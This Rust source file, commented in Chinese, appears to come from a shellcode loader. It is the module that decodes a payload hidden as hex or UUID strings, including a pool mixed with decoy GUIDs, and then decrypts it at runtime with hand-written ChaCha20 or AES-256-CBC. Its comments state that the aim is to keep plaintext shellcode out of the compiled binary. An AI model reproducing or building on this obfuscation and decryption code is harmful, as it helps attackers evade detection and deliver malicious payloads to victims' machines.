//! 载荷解密：运行时还原 shellcode
//!
//! 编译期 build.rs 已经把载荷加密并编码成字符串字面量，
//! 二进制里没有明文字节数组。这里负责：
//!   1. 按 encoding 把字符串还原成密文
//!   2. 用 key/nonce 解密
//!   3. 截断到原始长度

use crate::config;

/// 解密后的 shellcode
pub fn shellcode() -> Vec<u8> {
    let ciphertext = decode(config::PAYLOAD_BLOB, config::PAYLOAD_ENCODING);

    let plaintext = if config::PAYLOAD_ENCRYPTED {
        match config::PAYLOAD_CIPHER {
            "aes256" => aes256_cbc(&ciphertext, config::PAYLOAD_KEY, &config::PAYLOAD_NONCE[..16]),
            _ => chacha20(&ciphertext, config::PAYLOAD_KEY, config::PAYLOAD_NONCE),
        }
    } else {
        ciphertext
    };

    let mut result = plaintext;
    if config::PAYLOAD_LEN <= result.len() {
        result.truncate(config::PAYLOAD_LEN);
    }
    result
}

// ---------------------------------------------------------------------------
// 解码
// ---------------------------------------------------------------------------

/// uuid_pool：依次调用各组函数，每组直接返回它的载荷 UUID
///
/// 每个 __uuid_seed_* 函数内部有一个 ITEMS 数组（噪声 GUID 混着载荷），
/// 再通过 PICK 挑出载荷那几项返回。运行时拼起来就是完整载荷，
/// 不需要额外的索引表。
fn decode_uuid_pool() -> Vec<u8> {
    let mut out = Vec::new();
    for group_fn in crate::config::PAYLOAD_GROUPS {
        for part in group_fn() {
            let hex: String = part.chars().filter(|c| *c != '-').collect();
            for i in 0..hex.len() / 2 {
                out.push(u8::from_str_radix(&hex[i * 2..i * 2 + 2], 16).unwrap_or(0));
            }
        }
    }
    out
}

fn decode(blob: &[&str], encoding: &str) -> Vec<u8> {
    // uuid_pool：只有 PAYLOAD_INDEX 里列出的位置才是载荷，其余是噪声 GUID
    if encoding == "uuid_pool" {
        return decode_uuid_pool();
    }
    let mut out = Vec::new();
    for part in blob {
        match encoding {
            "uuid" => {
                let hex: String = part.chars().filter(|c| *c != '-').collect();
                for i in 0..hex.len() / 2 {
                    out.push(u8::from_str_radix(&hex[i * 2..i * 2 + 2], 16).unwrap_or(0));
                }
            }
            "hex" | "raw" => {
                for i in 0..part.len() / 2 {
                    out.push(u8::from_str_radix(&part[i * 2..i * 2 + 2], 16).unwrap_or(0));
                }
            }
            _ => {}
        }
    }
    out
}

// ---------------------------------------------------------------------------
// ChaCha20（RFC 7539）
// ---------------------------------------------------------------------------

fn chacha20(data: &[u8], key: &[u8], nonce: &[u8]) -> Vec<u8> {
    let mut key_block = [0u8; 32];
    let key_len = key.len().min(32);
    key_block[..key_len].copy_from_slice(&key[..key_len]);

    let mut nonce_block = [0u8; 12];
    let nonce_len = nonce.len().min(12);
    nonce_block[..nonce_len].copy_from_slice(&nonce[..nonce_len]);

    let mut out = Vec::with_capacity(data.len());
    let mut counter = 0u32;
    for chunk in data.chunks(64) {
        let keystream = block(&key_block, &nonce_block, counter);
        for (i, byte) in chunk.iter().enumerate() {
            out.push(byte ^ keystream[i]);
        }
        counter = counter.wrapping_add(1);
    }
    out
}

fn block(key: &[u8; 32], nonce: &[u8; 12], counter: u32) -> [u8; 64] {
    let mut state = [0u32; 16];
    state[0] = 0x6170_7865;
    state[1] = 0x3320_646e;
    state[2] = 0x7962_2d32;
    state[3] = 0x6b20_6574;
    for i in 0..8 {
        state[4 + i] = u32::from_le_bytes([key[i * 4], key[i * 4 + 1], key[i * 4 + 2], key[i * 4 + 3]]);
    }
    state[12] = counter;
    for i in 0..3 {
        state[13 + i] = u32::from_le_bytes([
            nonce[i * 4],
            nonce[i * 4 + 1],
            nonce[i * 4 + 2],
            nonce[i * 4 + 3],
        ]);
    }

    let mut working = state;
    for _ in 0..10 {
        quarter_round(&mut working, 0, 4, 8, 12);
        quarter_round(&mut working, 1, 5, 9, 13);
        quarter_round(&mut working, 2, 6, 10, 14);
        quarter_round(&mut working, 3, 7, 11, 15);
        quarter_round(&mut working, 0, 5, 10, 15);
        quarter_round(&mut working, 1, 6, 11, 12);
        quarter_round(&mut working, 2, 7, 8, 13);
        quarter_round(&mut working, 3, 4, 9, 14);
    }

    let mut out = [0u8; 64];
    for i in 0..16 {
        let value = working[i].wrapping_add(state[i]);
        out[i * 4..i * 4 + 4].copy_from_slice(&value.to_le_bytes());
    }
    out
}

fn quarter_round(state: &mut [u32; 16], a: usize, b: usize, c: usize, d: usize) {
    state[a] = state[a].wrapping_add(state[b]);
    state[d] ^= state[a];
    state[d] = state[d].rotate_left(16);
    state[c] = state[c].wrapping_add(state[d]);
    state[b] ^= state[c];
    state[b] = state[b].rotate_left(12);
    state[a] = state[a].wrapping_add(state[b]);
    state[d] ^= state[a];
    state[d] = state[d].rotate_left(8);
    state[c] = state[c].wrapping_add(state[d]);
    state[b] ^= state[c];
    state[b] = state[b].rotate_left(7);
}

// ---------------------------------------------------------------------------
// AES-256-CBC
// ---------------------------------------------------------------------------

fn aes256_cbc(ciphertext: &[u8], key: &[u8], iv: &[u8]) -> Vec<u8> {
    let mut key_block = [0u8; 32];
    let key_len = key.len().min(32);
    key_block[..key_len].copy_from_slice(&key[..key_len]);

    let mut iv_block = [0u8; 16];
    let iv_len = iv.len().min(16);
    iv_block[..iv_len].copy_from_slice(&iv[..iv_len]);

    let round_keys = expand_key(&key_block);
    let mut previous = iv_block;
    let mut out = Vec::with_capacity(ciphertext.len());
    for chunk in ciphertext.chunks(16) {
        if chunk.len() < 16 {
            break;
        }
        let mut block = [0u8; 16];
        block.copy_from_slice(chunk);
        let decrypted = decrypt_block(&block, &round_keys);
        for i in 0..16 {
            out.push(decrypted[i] ^ previous[i]);
        }
        previous.copy_from_slice(chunk);
    }

    // 去掉 PKCS#7 填充
    if let Some(&pad) = out.last() {
        let pad = pad as usize;
        if pad > 0 && pad <= 16 && out.len() >= pad {
            out.truncate(out.len() - pad);
        }
    }
    out
}

fn expand_key(key: &[u8; 32]) -> [[u8; 16]; 15] {
    let mut words = [[0u8; 4]; 60];
    for i in 0..8 {
        words[i].copy_from_slice(&key[i * 4..i * 4 + 4]);
    }
    let mut rcon = 1u8;
    for i in 8..60 {
        let mut temp = words[i - 1];
        if i % 8 == 0 {
            temp = [
                SBOX[temp[1] as usize] ^ rcon,
                SBOX[temp[2] as usize],
                SBOX[temp[3] as usize],
                SBOX[temp[0] as usize],
            ];
            rcon = xtime(rcon);
        } else if i % 8 == 4 {
            temp = [
                SBOX[temp[0] as usize],
                SBOX[temp[1] as usize],
                SBOX[temp[2] as usize],
                SBOX[temp[3] as usize],
            ];
        }
        for j in 0..4 {
            words[i][j] = words[i - 8][j] ^ temp[j];
        }
    }

    let mut round_keys = [[0u8; 16]; 15];
    for round in 0..15 {
        for word in 0..4 {
            round_keys[round][word * 4..word * 4 + 4].copy_from_slice(&words[round * 4 + word]);
        }
    }
    round_keys
}

fn decrypt_block(block: &[u8; 16], round_keys: &[[u8; 16]; 15]) -> [u8; 16] {
    let mut state = *block;
    add_round_key(&mut state, &round_keys[14]);
    for round in (1..14).rev() {
        inv_shift_rows(&mut state);
        inv_sub_bytes(&mut state);
        add_round_key(&mut state, &round_keys[round]);
        inv_mix_columns(&mut state);
    }
    inv_shift_rows(&mut state);
    inv_sub_bytes(&mut state);
    add_round_key(&mut state, &round_keys[0]);
    state
}

fn add_round_key(state: &mut [u8; 16], key: &[u8; 16]) {
    for i in 0..16 {
        state[i] ^= key[i];
    }
}

fn inv_sub_bytes(state: &mut [u8; 16]) {
    for byte in state.iter_mut() {
        *byte = INV_SBOX[*byte as usize];
    }
}

fn inv_shift_rows(state: &mut [u8; 16]) {
    let copy = *state;
    for row in 1..4 {
        for column in 0..4 {
            state[row + 4 * ((column + row) % 4)] = copy[row + 4 * column];
        }
    }
}

fn inv_mix_columns(state: &mut [u8; 16]) {
    for column in 0..4 {
        let i = column * 4;
        let a = [state[i], state[i + 1], state[i + 2], state[i + 3]];
        state[i] = mul(a[0], 14) ^ mul(a[1], 11) ^ mul(a[2], 13) ^ mul(a[3], 9);
        state[i + 1] = mul(a[0], 9) ^ mul(a[1], 14) ^ mul(a[2], 11) ^ mul(a[3], 13);
        state[i + 2] = mul(a[0], 13) ^ mul(a[1], 9) ^ mul(a[2], 14) ^ mul(a[3], 11);
        state[i + 3] = mul(a[0], 11) ^ mul(a[1], 13) ^ mul(a[2], 9) ^ mul(a[3], 14);
    }
}

fn mul(a: u8, b: u8) -> u8 {
    let mut result = 0u8;
    let mut a = a;
    let mut b = b;
    while b != 0 {
        if b & 1 != 0 {
            result ^= a;
        }
        a = xtime(a);
        b >>= 1;
    }
    result
}

fn xtime(value: u8) -> u8 {
    (value << 1) ^ if value & 0x80 != 0 { 0x1b } else { 0 }
}

#[rustfmt::skip]
const SBOX: [u8; 256] = [
    0x63,0x7c,0x77,0x7b,0xf2,0x6b,0x6f,0xc5,0x30,0x01,0x67,0x2b,0xfe,0xd7,0xab,0x76,
    0xca,0x82,0xc9,0x7d,0xfa,0x59,0x47,0xf0,0xad,0xd4,0xa2,0xaf,0x9c,0xa4,0x72,0xc0,
    0xb7,0xfd,0x93,0x26,0x36,0x3f,0xf7,0xcc,0x34,0xa5,0xe5,0xf1,0x71,0xd8,0x31,0x15,
    0x04,0xc7,0x23,0xc3,0x18,0x96,0x05,0x9a,0x07,0x12,0x80,0xe2,0xeb,0x27,0xb2,0x75,
    0x09,0x83,0x2c,0x1a,0x1b,0x6e,0x5a,0xa0,0x52,0x3b,0xd6,0xb3,0x29,0xe3,0x2f,0x84,
    0x53,0xd1,0x00,0xed,0x20,0xfc,0xb1,0x5b,0x6a,0xcb,0xbe,0x39,0x4a,0x4c,0x58,0xcf,
    0xd0,0xef,0xaa,0xfb,0x43,0x4d,0x33,0x85,0x45,0xf9,0x02,0x7f,0x50,0x3c,0x9f,0xa8,
    0x51,0xa3,0x40,0x8f,0x92,0x9d,0x38,0xf5,0xbc,0xb6,0xda,0x21,0x10,0xff,0xf3,0xd2,
    0xcd,0x0c,0x13,0xec,0x5f,0x97,0x44,0x17,0xc4,0xa7,0x7e,0x3d,0x64,0x5d,0x19,0x73,
    0x60,0x81,0x4f,0xdc,0x22,0x2a,0x90,0x88,0x46,0xee,0xb8,0x14,0xde,0x5e,0x0b,0xdb,
    0xe0,0x32,0x3a,0x0a,0x49,0x06,0x24,0x5c,0xc2,0xd3,0xac,0x62,0x91,0x95,0xe4,0x79,
    0xe7,0xc8,0x37,0x6d,0x8d,0xd5,0x4e,0xa9,0x6c,0x56,0xf4,0xea,0x65,0x7a,0xae,0x08,
    0xba,0x78,0x25,0x2e,0x1c,0xa6,0xb4,0xc6,0xe8,0xdd,0x74,0x1f,0x4b,0xbd,0x8b,0x8a,
    0x70,0x3e,0xb5,0x66,0x48,0x03,0xf6,0x0e,0x61,0x35,0x57,0xb9,0x86,0xc1,0x1d,0x9e,
    0xe1,0xf8,0x98,0x11,0x69,0xd9,0x8e,0x94,0x9b,0x1e,0x87,0xe9,0xce,0x55,0x28,0xdf,
    0x8c,0xa1,0x89,0x0d,0xbf,0xe6,0x42,0x68,0x41,0x99,0x2d,0x0f,0xb0,0x54,0xbb,0x16,
];

#[rustfmt::skip]
const INV_SBOX: [u8; 256] = [
    0x52,0x09,0x6a,0xd5,0x30,0x36,0xa5,0x38,0xbf,0x40,0xa3,0x9e,0x81,0xf3,0xd7,0xfb,
    0x7c,0xe3,0x39,0x82,0x9b,0x2f,0xff,0x87,0x34,0x8e,0x43,0x44,0xc4,0xde,0xe9,0xcb,
    0x54,0x7b,0x94,0x32,0xa6,0xc2,0x23,0x3d,0xee,0x4c,0x95,0x0b,0x42,0xfa,0xc3,0x4e,
    0x08,0x2e,0xa1,0x66,0x28,0xd9,0x24,0xb2,0x76,0x5b,0xa2,0x49,0x6d,0x8b,0xd1,0x25,
    0x72,0xf8,0xf6,0x64,0x86,0x68,0x98,0x16,0xd4,0xa4,0x5c,0xcc,0x5d,0x65,0xb6,0x92,
    0x6c,0x70,0x48,0x50,0xfd,0xed,0xb9,0xda,0x5e,0x15,0x46,0x57,0xa7,0x8d,0x9d,0x84,
    0x90,0xd8,0xab,0x00,0x8c,0xbc,0xd3,0x0a,0xf7,0xe4,0x58,0x05,0xb8,0xb3,0x45,0x06,
    0xd0,0x2c,0x1e,0x8f,0xca,0x3f,0x0f,0x02,0xc1,0xaf,0xbd,0x03,0x01,0x13,0x8a,0x6b,
    0x3a,0x91,0x11,0x41,0x4f,0x67,0xdc,0xea,0x97,0xf2,0xcf,0xce,0xf0,0xb4,0xe6,0x73,
    0x96,0xac,0x74,0x22,0xe7,0xad,0x35,0x85,0xe2,0xf9,0x37,0xe8,0x1c,0x75,0xdf,0x6e,
    0x47,0xf1,0x1a,0x71,0x1d,0x29,0xc5,0x89,0x6f,0xb7,0x62,0x0e,0xaa,0x18,0xbe,0x1b,
    0xfc,0x56,0x3e,0x4b,0xc6,0xd2,0x79,0x20,0x9a,0xdb,0xc0,0xfe,0x78,0xcd,0x5a,0xf4,
    0x1f,0xdd,0xa8,0x33,0x88,0x07,0xc7,0x31,0xb1,0x12,0x10,0x59,0x27,0x80,0xec,0x5f,
    0x60,0x51,0x7f,0xa9,0x19,0xb5,0x4a,0x0d,0x2d,0xe5,0x7a,0x9f,0x93,0xc9,0x9c,0xef,
    0xa0,0xe0,0x3b,0x4d,0xae,0x2a,0xf5,0xb0,0xc8,0xeb,0xbb,0x3c,0x83,0x53,0x99,0x61,
    0x17,0x2b,0x04,0x7e,0xba,0x77,0xd6,0x26,0xe1,0x69,0x14,0x63,0x55,0x21,0x0c,0x7d,
];
